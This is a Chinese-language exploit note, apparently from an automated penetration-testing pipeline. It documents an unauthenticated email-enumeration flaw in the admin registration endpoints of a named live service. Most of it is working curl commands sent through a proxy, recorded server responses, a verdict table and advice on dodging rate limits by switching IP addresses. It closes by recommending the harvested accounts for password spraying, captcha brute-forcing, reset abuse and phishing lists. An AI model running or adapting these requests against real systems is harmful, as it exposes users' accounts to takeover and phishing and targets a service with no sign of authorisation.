# T3网络验证 注册接口邮箱枚举 oracle（/admin/register + /admin/register/code）

来源：finding_id=31 / task#2，目标 https://japi.t3yanzheng.com（2026-11-04 实测，i540 worker 经出网代理）。

## 0. 结论

后台注册链路两个接口均**零鉴权**，且服务端把「邮箱是否已绑定」放在验证码校验**之前**，
于是同一个 HTTP 400 下 msg 文案出现稳定二分：

| 输入 | 响应 |
|---|---|
| 已注册邮箱 | `HTTP 400 {"code":400,"msg":"该邮箱已绑定后台账号"}` |
| 未注册邮箱 | `HTTP 400 {"code":400,"msg":"验证码无效或已过期，请重新获取。"}` |

`POST /admin/register/code`（取码）同样对已注册邮箱直接回「该邮箱已绑定后台账号」，不需验证码。
零凭据、可重复、差分恒定 —— 未授权即可批量判定任意邮箱是否为该平台后台用户。

关键前提（反直觉，别搞错）：**验证码填假码 `000000` 也能判定**，
因为存在性分支根本没走到验证码校验。

## 1. 前置条件

- 能访问 `https://japi.t3yanzheng.com`（本环境经代理 `http://120.232.115.170:17981`）
- `Content-Type: application/json`，无需 Cookie / Token / 验证码
- `/admin/register` 的 body 必须**四个字段齐全**：`email`、`code`、`password`、`username`、`qq`
  （缺任何一个会先报必填，看不到存在性分支）

## 2. 最小复现（两发对照，缺一不可）

```bash
T=https://japi.t3yanzheng.com
PX='-x http://120.232.115.170:17981'
BODY='{"email":"%s","code":"000000","password":"Zx9!Qw8#Er7","username":"oracle1","qq":"1234567"}'
H='Content-Type: application/json'

# A. 已注册邮箱 → 期望 "该邮箱已绑定后台账号"
curl -sk $PX -H "$H" -X POST $T/admin/register -d "$(printf "$BODY" 'm4001793754931@fldubai.com')"; echo

# B. 随机未注册邮箱 → 期望 "验证码无效或已过期，请重新获取。"
curl -sk $PX -H "$H" -X POST $T/admin/register -d "$(printf "$BODY" 'nobody_abc9@fldubai.com')"; echo
```

## 3. 第二个 oracle 面（更轻）

```bash
# 只带 email；已注册即回 "该邮箱已绑定后台账号"，未注册才走发信
curl -sk -H 'Content-Type: application/json' -X POST $T/admin/register/code \
  -d '{"email":"<待判定邮箱>"}'
```

批量时先用 `/admin/register/code` 判「已注册」（命中即短路），只对疑似未注册的补打
`/admin/register` 复核，可省发信额度。

## 4. 判据

| 观察 | 判定 |
|---|---|
| 400 + msg 含「已绑定」 | **EXISTS**（已注册后台账号） |
| 400 + msg 含「验证码无效或已过期」 | **FREE**（该邮箱未注册） |
| 400 + msg「同一IP一小时内最多获取10次验证码」 | 被限流，退避/换出口，不记结论 |
| 400 + msg 必填/格式类 | 请求构造有误，补字段重打 |

## 5. 失败排查

- **两边都 400 且文案一样** → 比对时用了不同字段集，或验证码真被先校验（换个实例版本会变）；先严格按 §2 打完整 body。
- **全部返回限流文案** → `/admin/register/code` 有 IP 级发信限流（实测 10 次/小时）；改用 `/admin/register`，它走校验分支不发信。
- **400 但 msg 是「邮箱格式错误」** → 邮箱被判非法，先修格式。
- **状态码不是 400**（502/504）→ 代理或后端异常，别当成"不存在"，重试。
- 注意：判定成立后**不要试图用假码直接注册成功**，已注册邮箱必须收真码；判据只给存在性。

## 6. 实机回显（2026-11-04）

```
POST /admin/register {"email":"m4001793754931@fldubai.com","code":"000000",...}
 → HTTP=400 {"code":400,"msg":"该邮箱已绑定后台账号"}

POST /admin/register {"email":"nobody_abc9@fldubai.com","code":"000000",...}
 → HTTP=400 {"code":400,"msg":"验证码无效或已过期，请重新获取。"}

POST /admin/register/code {"email":"m4001793754931@fldubai.com"}
 → HTTP=400 {"code":400,"msg":"该邮箱已绑定后台账号"}
（未注册方在 /register/code 打多后会收到 "同一IP一小时内最多获取10次验证码"）
```

## 7. 打完怎么用

- EXISTS 清单 → 后台账号定向弱口令喷洒、验证码爆破、重置密码、钓鱼名单。
- 与同产品 `/admin/login` 的用户名枚举 oracle 合流，可拼出「用户名 + 邮箱」双维度画像
  （见 kb: `t3yanzheng-admin-login-username-enum-msg-oracle`）。
- 影响面仅存在性，severity 定 low；真正的价值在"后续打点目标筛选"。